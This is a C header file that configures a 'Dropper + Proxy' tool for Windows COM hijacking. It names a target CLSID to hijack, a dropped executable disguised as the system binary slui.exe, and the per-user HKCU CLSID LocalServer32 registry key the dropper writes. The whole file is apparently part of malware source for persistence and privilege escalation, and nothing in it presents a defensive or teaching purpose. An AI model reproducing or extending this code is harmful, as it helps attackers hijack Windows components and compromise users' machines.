/*
 * config.h – Shared configuration for Dropper + Proxy
 */
#pragma once

// Target COM class to hijack
#define TARGET_CLSID     L"{F87B28F1-DA9A-4F35-8EC0-800EFCF26B83}"

// Path to the ORIGINAL legitimate COM server (fallback if not found in registry)
#define ORIGINAL_SERVER  L"C:\\Windows\\System32\\slui.exe"

// Name of the dropped proxy executable (used by dropper)
#define PROXY_FILENAME   L"slui.exe"

// Registry key used by dropper to store the original server path
#define ORIG_SERVER_REG_KEY L"HKCU\\Software\\Classes\\CLSID\\" TARGET_CLSID L"\\LocalServer32"